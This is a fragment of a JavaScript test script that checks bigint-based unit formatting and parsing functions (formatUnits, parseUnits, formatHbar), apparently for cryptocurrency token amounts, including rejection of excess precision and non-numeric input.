await check("units format and parse without floating point", async () => {
  const { formatUnits, parseUnits, formatHbar } = await import("../lib/networks");
  assert.equal(formatUnits(10_000n, 6), "0.01");
  assert.equal(formatUnits(-123_456_789n, 8), "-1.23456789");
  assert.equal(formatHbar(100_000_000n), "1");
  assert.equal(parseUnits("0.01", 6), 10_000n);
  assert.equal(parseUnits("12", 8), 1_200_000_000n);
  assert.throws(() => parseUnits("0.0000001", 6));
  assert.throws(() => parseUnits("abc", 6));
});

console.log(`\n${passed} checks passed.`);
